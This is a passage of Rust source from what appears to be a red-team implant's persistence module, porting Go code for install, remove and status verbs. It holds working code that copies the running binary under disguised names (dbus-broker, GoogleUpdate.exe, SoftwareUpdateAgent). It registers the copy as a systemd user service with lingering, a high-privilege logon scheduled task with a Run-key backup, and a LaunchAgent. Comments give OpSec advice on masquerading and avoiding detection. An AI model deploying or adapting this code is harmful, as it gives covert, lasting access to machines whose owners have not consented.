    // THE SHARED PARSER, as Go uses here (`persistFactsVerb` calls
    // `parseKVFlags` and only wraps its error). This verb used to carry a second
    // one of its own, and the two disagreed on five of eight measured shapes —
    // TWO of them in the DECISION and not merely in the wording:
    //
    //   --a=1 --a=2    Go `map[a:2]`, the second copy `map[a:1 a:2]`: a map
    //                  assignment takes the last value, a Vec of pairs keeps both
    //   --name="a b"   Go `map[name:a b]`, the second copy refused `"b\""` —
    //                  it split on whitespace and had no quote handling at all
    //   x              Go `unexpected argument "x" (want --flag=value)`
    //   --locator      Go `flag "--locator" needs a value (want --flag=value)`
    //
    // The quoted form is not a curiosity: a param value is a PATH, and the
    // reference's own reason for `splitArgs` is that a path may contain a space.
    let flags =
        crate::persist_apply::parse_kv_flags(args).map_err(|e| format!("persist facts: {e}"))?;
    if !flags.is_empty() {
        // Go prints a map, whose keys it SORTS, so the text is deterministic —
        // through the same renderer `persist scan` echoes its params through.
        return Err(format!(
            "persist facts: takes no params, got {}",
            crate::persist_apply::go_map_format(&flags)
        ));
    }
    let hostname = crate::commands::hostname();
    Ok(facts_reply(
        &machine_id(),
        &hostname,
        &boot_platform(),
        &primary_mac(),
    ))
}

// ── `install` / `remove` / `status`: the three classic mechanisms ───────────
//
// The contract is `core-rs/testdata/persist-install-vectors.json`.
//
// A systemd user unit on Linux, a Run key plus a scheduled task on Windows, a
// LaunchAgent on macOS — each of them a USER-level mechanism needing no root,
// each writing a file whose contents are the next section's whole subject.

/// The flags whose values must never reach a persisted artefact.
///
/// Both the `--x` and `-x` spellings, because Go's own flag package accepts
/// either.
pub const SENSITIVE_FLAGS: &[&str] = &[
    "--psk",
    "-psk",
    "--key",
    "-key",
    "--secret",
    "-secret",
    "--token",
    "-token",
    "--password",
    "-password",
    "--pass",
    "-pass",
    "--hash",
    "-hash",
];

/// Drop every sensitive flag AND its value, and rejoin the rest with spaces.
///
/// THIS IS THE MOST CONSEQUENTIAL FUNCTION IN THE FILE. Its output goes into a
/// systemd unit, a launchd plist and a scheduled task, where it sits on disk for
/// the whole engagement and is readable by anybody who can read the file. A
/// `--psk` that survived is the whole mesh.
///
/// Three behaviours are the reference's and are reproduced rather than improved
/// on, because a port that "fixed" one would write a different unit than the Go
/// rascal beside it:
///
/// - A SENSITIVE FLAG TAKES ITS VALUE WITH IT. Dropping only the flag would
///   leave the secret behind as a bare positional argument.
/// - THE MATCH IS EXACT OR `=`-PREFIXED, NOT A SUBSTRING. `--pskfile /tmp/k` is
///   KEPT (a path to a key is not the key), and so is `--passphrase=SECRET` —
///   the list carries `--pass` and `--password` and matches neither. The second
///   is a real gap, recorded in the vectors; widening the list changes what
///   every Go rascal writes and is the operator's call.
/// - A SENSITIVE FLAG WITH NO VALUE EATS THE NEXT TOKEN. `--psk --listen 4001`
///   becomes `4001`, because the skip is unconditional.
///
/// The comparison folds case and the OUTPUT DOES NOT: a kept argument keeps the
/// case the operator typed, so their own paths are not rewritten.
pub fn sanitize_args_from<S: AsRef<str>>(args: &[S]) -> String {
    let mut out: Vec<&str> = Vec::new();
    let mut skip = false;
    for arg in args {
        let arg = arg.as_ref();
        if skip {
            skip = false;
            continue;
        }
        let lower = arg.to_lowercase();
        let mut sensitive = false;
        for sf in SENSITIVE_FLAGS {
            if lower.starts_with(&format!("{sf}=")) {
                sensitive = true;
                break;
            }
            if lower == *sf {
                skip = true;
                sensitive = true;
                break;
            }
        }
        if !sensitive {
            out.push(arg);
        }
    }
    out.join(" ")
}

/// This process's own arguments, sanitized.
pub fn sanitize_args() -> String {
    let args: Vec<String> = std::env::args().skip(1).collect();
    sanitize_args_from(&args)
}

pub const LINUX_SERVICE_NAME: &str = "dbus-session-bridge";
pub const LINUX_INSTALL_DIR: &str = "/var/lib/.dbus";
pub const LINUX_BINARY_NAME: &str = "dbus-broker";

pub const WINDOWS_TASK_NAME: &str = "ChromeUpdateCheck";
pub const WINDOWS_INSTALL_DIR: &str = r"C:\ProgramData\Google\Update";
pub const WINDOWS_BINARY_NAME: &str = "GoogleUpdate.exe";
pub const WINDOWS_RUN_KEY: &str = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run";

pub const DARWIN_LABEL: &str = "com.softwareupdate.agent";
pub const DARWIN_VENDOR_DIR: &str = "SoftwareUpdate";
pub const DARWIN_BINARY_NAME: &str = "SoftwareUpdateAgent";

/// Where Linux looks when `$HOME` is unset.
pub const LINUX_HOME_FALLBACK: &str = "/root";
/// And macOS — A DIFFERENT PATH. Root's home is `/var/root` there, so a port
/// using one fallback for both would write to a directory that does not exist.
pub const DARWIN_HOME_FALLBACK: &str = "/var/root";

/// `persistence removed`, on all three platforms.
pub const REMOVED: &str = "persistence removed";

#[cfg_attr(target_os = "windows", allow(dead_code))]
fn home_or(fallback: &str) -> String {
    match std::env::var("HOME") {
        Ok(h) if !h.is_empty() => h,
        _ => fallback.to_string(),
    }
}

// THE PATH HELPERS TAKE THEIR HOME AND ARE COMPILED EVERYWHERE, for the same
// reason the probe catalogues are data: a Linux path built only on Linux is a
// path this Mac cannot check. Each builds the separator ITS OWN platform uses,
// not the host's — Go's filepath.Join is host-dependent, and a Windows path
// assembled on a Unix host would carry a forward slash.
//
// AND EACH ONE CLEANS, because `filepath.Join` does and a format string does
// not. With `HOME=/` the reference writes `/.config/...` and these wrote
// `//.config/...` — in the operator-facing success line AND in the LOCATOR the
// console's ledger keys on, so `persist revert` would look up a key that does
// not match the one `apply` stored and an operator could not remove what they
// had just installed. A bare `/` is what a container started with `HOME=/`
// gives, which is not exotic.
//
// THE CONTRACT DID NOT COVER IT, which is why it survived a conformance suite:
// `persist-install-vectors.json` carried `/home/op` and `""` and nothing in
// between. The `HOME=/` rows were added to the GO emitter first — so the
// expected values are the reference's own `filepath.Join` output and not this
// side's guess — and then this side was made to match. Review A-I3, 2026-12-07.
//
// `dylib_proxy::clean` is the port of Go's lexical `filepath.Clean` that the
// dylib family already carries, with 21 vector rows behind it. Reused rather
// than written again.
use crate::dylib_proxy::clean as go_clean;

/// `<home>/.config/systemd/user/<service>.service`
pub fn linux_unit_path_for(home: &str) -> String {
    let home = if home.is_empty() {
        LINUX_HOME_FALLBACK
    } else {
        home
    };
    go_clean(&format!(
        "{home}/.config/systemd/user/{LINUX_SERVICE_NAME}.service"
    ))
}

/// `/var/lib/.dbus/dbus-broker`. System-wide, and the leading dot keeps it out
/// of a casual `ls`.
pub fn linux_target_binary() -> String {
    format!("{LINUX_INSTALL_DIR}/{LINUX_BINARY_NAME}")
}

/// `$HOME`, or `/var/root`.
pub fn darwin_home_for(home: &str) -> String {
    if home.is_empty() {
        DARWIN_HOME_FALLBACK.to_string()
    } else {
        home.to_string()
    }
}

/// `<home>/Library/LaunchAgents/<label>.plist`
pub fn darwin_plist_path_for(home: &str) -> String {
    go_clean(&format!(
        "{}/Library/LaunchAgents/{DARWIN_LABEL}.plist",
        darwin_home_for(home)
    ))
}

/// `<home>/Library/Application Support/SoftwareUpdate`
///
/// A NON-hidden vendor directory, deliberately: a dot-directory under
/// Application Support is itself an anomaly there.
pub fn darwin_install_dir_for(home: &str) -> String {
    go_clean(&format!(
        "{}/Library/Application Support/{DARWIN_VENDOR_DIR}",
        darwin_home_for(home)
    ))
}

pub fn darwin_target_binary_for(home: &str) -> String {
    go_clean(&format!(
        "{}/{DARWIN_BINARY_NAME}",
        darwin_install_dir_for(home)
    ))
}

/// `C:\ProgramData\Google\Update\GoogleUpdate.exe`
pub fn windows_target_binary() -> String {
    format!("{WINDOWS_INSTALL_DIR}\\{WINDOWS_BINARY_NAME}")
}

/// The systemd user unit.
///
/// `args` is already sanitized. ExecStart carries it VERBATIM, so a secret that
/// survived redaction would sit in a world-readable unit file. With no arguments
/// the line ends in a TRAILING SPACE, which is what Go's format string produces
/// and which a port that trimmed would get wrong.
pub fn linux_unit_content(target: &str, args: &str) -> String {
    format!(
        "[Unit]\n\
         Description=D-Bus Session Bridge\n\
         After=network-online.target\n\
         Wants=network-online.target\n\
         \n\
         [Service]\n\
         Type=simple\n\
         ExecStart={target} {args}\n\
         Restart=always\n\
         RestartSec=30\n\
         \n\
         [Install]\n\
         WantedBy=default.target\n"
    )
}

/// The user LaunchAgent plist.
///
/// THERE IS NO XML ESCAPING, and that is the reference's behaviour rather than
/// an oversight this port should correct: `&` and `<` go through raw, producing
/// a plist that is not valid XML. It is survivable because the failure is LOUD —
/// launchctl refuses the job and the install reports that instead of claiming an
/// active agent — and escaping here would change the bytes every Go rascal
/// writes, so the two would disagree on every path.
///
/// The target is the FIRST ProgramArguments element; the sanitized arguments
/// follow it, one `<string>` each.
pub fn darwin_plist_content(label: &str, target: &str, args: &[String]) -> String {
    let mut arg_elements = format!("    <string>{target}</string>\n");
    for a in args {
        arg_elements.push_str(&format!("    <string>{a}</string>\n"));
    }
    format!(
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n\
         <!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\"\n\
         \x20 \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n\
         <plist version=\"1.0\">\n\
         <dict>\n\
         \x20 <key>Label</key>\n\
         \x20 <string>{label}</string>\n\
         \x20 <key>ProgramArguments</key>\n\
         \x20 <array>\n\
         {arg_elements}  </array>\n\
         \x20 <key>RunAtLoad</key>\n\
         \x20 <true/>\n\
         \x20 <key>KeepAlive</key>\n\
         \x20 <true/>\n\
         \x20 <key>StandardErrorPath</key>\n\
         \x20 <string>/dev/null</string>\n\
         \x20 <key>StandardOutPath</key>\n\
         \x20 <string>/dev/null</string>\n\
         </dict>\n\
         </plist>\n"
    )
}

/// The command line both the scheduled task and the Run key carry.
///
/// ONE CONSTRUCTION, because Go wrote it out twice and two copies of a quoting
/// decision is how a task and a registry value come to disagree about where the
/// binary is. The target is quoted and the args are not: they arrive already
/// joined by spaces, so an argument containing a space is indistinguishable from
/// two by the time it gets here, and quoting them as one token would be a guess.
pub fn windows_run_command(target: &str, args: &str) -> String {
    format!("\"{target}\" {args}")
}

pub fn linux_installed_line(target: &str, unit_path: &str) -> String {
    format!("installed: {target} → {unit_path} (systemd user service)")
}

/// Names only the binary: the task name and the Run key are fixed constants.
pub fn windows_installed_line(target: &str) -> String {
    format!("installed: {target} (schtasks + registry run key)")
}

/// Appended to EVERY successful darwin install.
///
/// It names three things the install cannot fix for the operator: the copied
/// binary keeps whatever signature it had, the label and paths are fixed
/// defaults that correlate across deployments, and this is a user agent and not
/// a root LaunchDaemon. A port that shortened it would drop a warning the
/// operator acts on, so it is reproduced whole and a vector checks it.
pub const DARWIN_OPSEC_WARNING: &str = "\n⚠ OpSec: the copied binary keeps its ORIGINAL code signature (likely unsigned/ad-hoc). An unsigned LaunchAgent target is itself an IOC on modern macOS and may be blocked or logged when spawned — ad-hoc-sign it. The label, install path and binary name are fixed defaults (correlatable across deployments) and are visible in the plist; override them per engagement. A LaunchDaemon (root, boot-time) was NOT used — this is a user agent (no root).";

/// Carries the method launchctl accepted, so the operator can tell a modern
/// bootstrap from the legacy fallback.
pub fn darwin_installed_line(target: &str, plist_path: &str, method: &str) -> String {
    format!(
        "installed: {target} → {plist_path} (launchd user agent, {method}){DARWIN_OPSEC_WARNING}"
    )
}

/// What every verb answers off the three supported platforms.
///
/// AN ERROR, unlike `gatekeeper`'s off-platform report: there is no honest
/// partial answer to "install persistence", so there is nothing to report.
pub fn unsupported_os() -> String {
    format!("unsupported OS: {}", goos())
}

/// Fire and forget, as the reference's own `run` does.
///
/// EVERY ERROR IS IGNORED, deliberately: these are the enable/start/reload steps
/// around a unit that is already on disk. A failed `systemctl --user start` on a
/// host with no session bus is not a failed install — the unit is written and
/// will run at the next login — and reporting it as one would send the operator
/// looking for something to clean that is working as intended.
fn run_quiet(program: &str, args: &[&str]) {
    let _ = std::process::Command::new(program)
        .args(args)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status();
}

/// stdout and stderr together, as Go's `CombinedOutput` gives, plus whether the
/// command succeeded. A command that could not be spawned at all reads as
/// failure with no output, which is what Go's nil slice gives too.
fn combined_output(program: &str, args: &[&str]) -> (bool, String) {
    match std::process::Command::new(program).args(args).output() {
        Ok(out) => {
            let mut s = String::from_utf8_lossy(&out.stdout).into_owned();
            s.push_str(&String::from_utf8_lossy(&out.stderr));
            (out.status.success(), s.trim().to_string())
        }
        Err(_) => (false, String::new()),
    }
}

/// Write `data` to `path`, creating it with `mode`.
///
/// The mode applies AT CREATION only, which is `os.WriteFile`'s behaviour too: a
/// file that already exists keeps the permissions it has. Reproduced rather than
/// tightened, because a chmod on every write would change the artefact's mtime
/// and mode on a re-install that Go leaves alone.
#[cfg(unix)]
fn write_with_mode(path: &str, data: &[u8], mode: u32) -> std::io::Result<()> {
    use std::io::Write;
    use std::os::unix::fs::OpenOptionsExt;
    let mut f = std::fs::OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(true)
        .mode(mode)
        .open(path)?;
    f.write_all(data)
}

#[cfg(not(unix))]
fn write_with_mode(path: &str, data: &[u8], _mode: u32) -> std::io::Result<()> {
    std::fs::write(path, data)
}

/// Copy this binary to `target`, creating `dir` first.
///
/// Shared by all three platforms, because all three do exactly this and the
/// error prefixes an operator reads are the same three. THE ORDER MATTERS: the
/// directory, then the read, then the write — so a host where the read fails
/// has an empty directory and nothing else, and the operator's `remove` has
/// nothing to find.
fn stage_self(dir: &str, target: &str) -> Result<(), String> {
    let self_path =
        crate::commands::self_exe_path().map_err(|e| format!("cannot locate self: {e}"))?;
    std::fs::create_dir_all(dir).map_err(|e| format!("mkdir: {e}"))?;
    let data = std::fs::read(&self_path).map_err(|e| format!("read self: {e}"))?;
    write_with_mode(target, &data, 0o755).map_err(|e| format!("write target: {e}"))?;
    Ok(())
}

/// `persist install`.
pub fn install() -> Result<String, String> {
    platform_install()
}

/// `persist remove`.
pub fn remove() -> Result<String, String> {
    platform_remove()
}

/// `persist status`.
pub fn status() -> Result<String, String> {
    platform_status()
}

#[cfg(target_os = "linux")]
fn platform_install() -> Result<String, String> {
    let target = linux_target_binary();
    stage_self(LINUX_INSTALL_DIR, &target)?;

    let unit_path = linux_unit_path_for(&home_or(LINUX_HOME_FALLBACK));
    let unit_dir = unit_path
        .rsplit_once('/')
        .map(|(d, _)| d.to_string())
        .unwrap_or_default();
    std::fs::create_dir_all(&unit_dir).map_err(|e| format!("mkdir unit dir: {e}"))?;

    let unit = linux_unit_content(&target, &sanitize_args());
    write_with_mode(&unit_path, unit.as_bytes(), 0o644).map_err(|e| format!("write unit: {e}"))?;

    run_quiet("systemctl", &["--user", "daemon-reload"]);
    run_quiet("systemctl", &["--user", "enable", LINUX_SERVICE_NAME]);
    run_quiet("systemctl", &["--user", "start", LINUX_SERVICE_NAME]);
    // Lingering, so the user service runs without a login session. Without it
    // the unit is written and simply never starts until somebody logs in, which
    // looks like a failed install and is not one.
    if let Ok(user) = std::env::var("USER") {
        if !user.is_empty() {
            run_quiet("loginctl", &["enable-linger", &user]);
        }
    }

    Ok(linux_installed_line(&target, &unit_path))
}

#[cfg(target_os = "linux")]
fn platform_remove() -> Result<String, String> {
    let unit_path = linux_unit_path_for(&home_or(LINUX_HOME_FALLBACK));
    run_quiet("systemctl", &["--user", "stop", LINUX_SERVICE_NAME]);
    run_quiet("systemctl", &["--user", "disable", LINUX_SERVICE_NAME]);
    let _ = std::fs::remove_file(&unit_path);
    let _ = std::fs::remove_file(linux_target_binary());
    run_quiet("systemctl", &["--user", "daemon-reload"]);
    Ok(REMOVED.to_string())
}

#[cfg(target_os = "linux")]
fn platform_status() -> Result<String, String> {
    let (ok, out) = combined_output("systemctl", &["--user", "is-active", LINUX_SERVICE_NAME]);
    if !ok {
        // systemctl's own word in parentheses, so the operator sees what it
        // said rather than a generic miss.
        return Ok(format!("service: inactive ({out})"));
    }
    Ok(format!("service: {out}"))
}

#[cfg(target_os = "macos")]
fn platform_install() -> Result<String, String> {
    let home = home_or(DARWIN_HOME_FALLBACK);
    let dir = darwin_install_dir_for(&home);
    let target = darwin_target_binary_for(&home);
    stage_self(&dir, &target)?;

    let args: Vec<String> = sanitize_args()
        .split_whitespace()
        .map(|s| s.to_string())
        .collect();
    let plist = darwin_plist_content(DARWIN_LABEL, &target, &args);
    let plist_path = darwin_plist_path_for(&home);
    let plist_dir = plist_path
        .rsplit_once('/')
        .map(|(d, _)| d.to_string())
        .unwrap_or_default();
    std::fs::create_dir_all(&plist_dir).map_err(|e| format!("mkdir plist dir: {e}"))?;
    write_with_mode(&plist_path, plist.as_bytes(), 0o644)
        .map_err(|e| format!("write plist: {e}"))?;

    // THE FILES ARE ON DISK AND THE JOB MAY STILL BE REFUSED, and that is
    // reported rather than smoothed over: claiming an active agent when
    // launchctl said no would send the operator away believing they have
    // persistence they do not have — and leave two files behind that nobody is
    // looking for.
    let method = load_launch_agent(&plist_path)
        .map_err(|e| format!("plist written to {plist_path} but launchctl refused it: {e}"))?;
    Ok(darwin_installed_line(&target, &plist_path, &method))
}

/// Bootstrap the agent with the modern (Big Sur and later) launchctl API,
/// falling back to the legacy `load -w` only if that fails.
///
/// Returns the method that worked, so the operator can tell the two apart — and
/// an error describing BOTH failures, so a rejected load is never reported as
/// success.
#[cfg(target_os = "macos")]
fn load_launch_agent(plist_path: &str) -> Result<String, String> {
    let uid = unsafe { libc::getuid() };
    let domain = format!("gui/{uid}");
    let (ok, out) = combined_output("launchctl", &["bootstrap", &domain, plist_path]);
    if ok {
        return Ok(format!("bootstrap {domain}"));
    }
    let (ok2, out2) = combined_output("launchctl", &["load", "-w", plist_path]);
    if ok2 {
        return Ok("load -w (legacy)".to_string());
    }
    Err(format!(
        "bootstrap failed ({out}); legacy load failed ({out2})"
    ))
}

#[cfg(target_os = "macos")]
fn platform_remove() -> Result<String, String> {
    let home = home_or(DARWIN_HOME_FALLBACK);
    let plist_path = darwin_plist_path_for(&home);
    let uid = unsafe { libc::getuid() };
    let service = format!("gui/{uid}/{DARWIN_LABEL}");
    if std::process::Command::new("launchctl")
        .args(["bootout", &service])
        .status()
        .map(|s| !s.success())
        .unwrap_or(true)
    {
        // Legacy fallback, for a host where bootout is unavailable or the job
        // was loaded the old way.
        run_quiet("launchctl", &["unload", &plist_path]);
    }
    let _ = std::fs::remove_file(&plist_path);
    let _ = std::fs::remove_file(darwin_target_binary_for(&home));
    Ok(REMOVED.to_string())
}

#[cfg(target_os = "macos")]
fn platform_status() -> Result<String, String> {
    let (ok, out) = combined_output("launchctl", &["list", DARWIN_LABEL]);
    if !ok {
        return Ok("agent: not loaded".to_string());
    }
    Ok(format!("agent: loaded\n{out}"))
}

#[cfg(target_os = "windows")]
fn platform_install() -> Result<String, String> {
    // UNVERIFIED ON ANY HOST AVAILABLE TO THIS BRANCH. The steps and their
    // error prefixes are the reference's; what is not claimed is that they have
    // been observed.
    let target = windows_target_binary();
    stage_self(WINDOWS_INSTALL_DIR, &target)?;

    let cmd = windows_run_command(&target, &sanitize_args());
    let (ok, out) = combined_output(
        "schtasks",
        &[
            "/Create",
            "/TN",
            WINDOWS_TASK_NAME,
            "/TR",
            &cmd,
            "/SC",
            "ONLOGON",
            "/RL",
            "HIGHEST",
            "/F",
        ],
    );
    if !ok {
        return Err(format!("schtasks create: {out}"));
    }

    // The Run key is a BACKUP and its failure is ignored, as the reference
    // ignores it: the task is already registered, so a refused registry write
    // is a weaker install rather than no install.
    run_quiet(
        "reg",
        &[
            "add",
            WINDOWS_RUN_KEY,
            "/v",
            WINDOWS_TASK_NAME,
            "/t",
            "REG_SZ",
            "/d",
            &cmd,
            "/f",
        ],
    );

    Ok(windows_installed_line(&target))
}

#[cfg(target_os = "windows")]
fn platform_remove() -> Result<String, String> {
    run_quiet("schtasks", &["/Delete", "/TN", WINDOWS_TASK_NAME, "/F"]);
    run_quiet(
        "reg",
        &["delete", WINDOWS_RUN_KEY, "/v", WINDOWS_TASK_NAME, "/f"],
    );
    let _ = std::fs::remove_file(windows_target_binary());
    Ok(REMOVED.to_string())
}

#[cfg(target_os = "windows")]
fn platform_status() -> Result<String, String> {
    let (ok, out) = combined_output(
        "schtasks",
        &["/Query", "/TN", WINDOWS_TASK_NAME, "/FO", "LIST"],
    );
    if !ok {
        return Ok("task: not found".to_string());
    }
    for line in out.lines() {
        if line.contains("Status:") {
            return Ok(format!("task: {}", line.trim()));
        }
    }
    Ok("task: registered".to_string())
}

#[cfg(not(any(target_os = "linux", target_os = "macos", target_os = "windows")))]
fn platform_install() -> Result<String, String> {
    Err(unsupported_os())
}

#[cfg(not(any(target_os = "linux", target_os = "macos", target_os = "windows")))]
fn platform_remove() -> Result<String, String> {
    Err(unsupported_os())
}

#[cfg(not(any(target_os = "linux", target_os = "macos", target_os = "windows")))]
fn platform_status() -> Result<String, String> {
    Err(unsupported_os())
}

/// `persist`, as the console calls it.
///
/// AN UNKNOWN VERB IS THE USAGE LINE AND NOT AN ERROR, which is the reference's
/// choice and worth keeping: a typo should put the list of verbs in front of the
/// operator, not a refusal they have to read twice. The empty argument does the
/// same thing for the same reason. The line itself is [`USAGE`], declared at the
/// top of this file — its verb ORDER is the reference's, not alphabetical and
/// not `KNOWN_VERBS`', because an operator who greps for it gets the same bytes
/// from either core.
///
/// `--wire` IS A FLAG AND NOT A VERB, so it is absent from the usage line.
/// Anything that is not exactly `--wire` — including a typo such as `--wirre` —
/// keeps the human output byte for byte, which is the honest degradation path
/// for a console talking to a core that predates the flag: the core answers with
/// prose, the console's parser refuses the prose, and the card shows "not
/// probed" with its own reason rather than misreading a verb both sides have but
/// only one understands.
pub fn persist(args: &str) -> Result<String, String> {
    let (sub, rest) = split_subcommand(args);
    if sub.is_empty() {
        return Ok(USAGE.into());
    }
    match sub {
        "install" => install(),
        "remove" => remove(),
        "status" => status(),
        "probe" => {
            if rest.trim() == "--wire" {
                // THE PLATFORM IS READ AT RUNTIME, not taken from the cfg that
                // selected which probes compiled in: they are the same fact, so
                // there is no second source to drift from this one.
                let lines: Vec<crate::persistwire::ProbeLine> = probe_all()
                    .into_iter()
                    .map(|r| crate::persistwire::ProbeLine {
                        name: r.name,
                        feasible: r.feasible,
                        reason: r.reason,
                        risk: r.risk_level,
                    })
                    .collect();
                return Ok(crate::persistwire::encode_probe_reply(goos(), &lines));
            }
            Ok(render_probes(&probe_all()))
        }
        "apply" => crate::persist_apply::apply_verb(rest),
        "revert" => crate::persist_apply::revert_verb(rest),
        "verify" => crate::persist_apply::verify_verb(rest),
        "probe-locator" => crate::persist_apply::probe_locator_verb(rest),
        "scan" => crate::persist_apply::scan_verb(rest),
        "facts" => facts(rest),
        _ => Ok(USAGE.into()),
    }
}
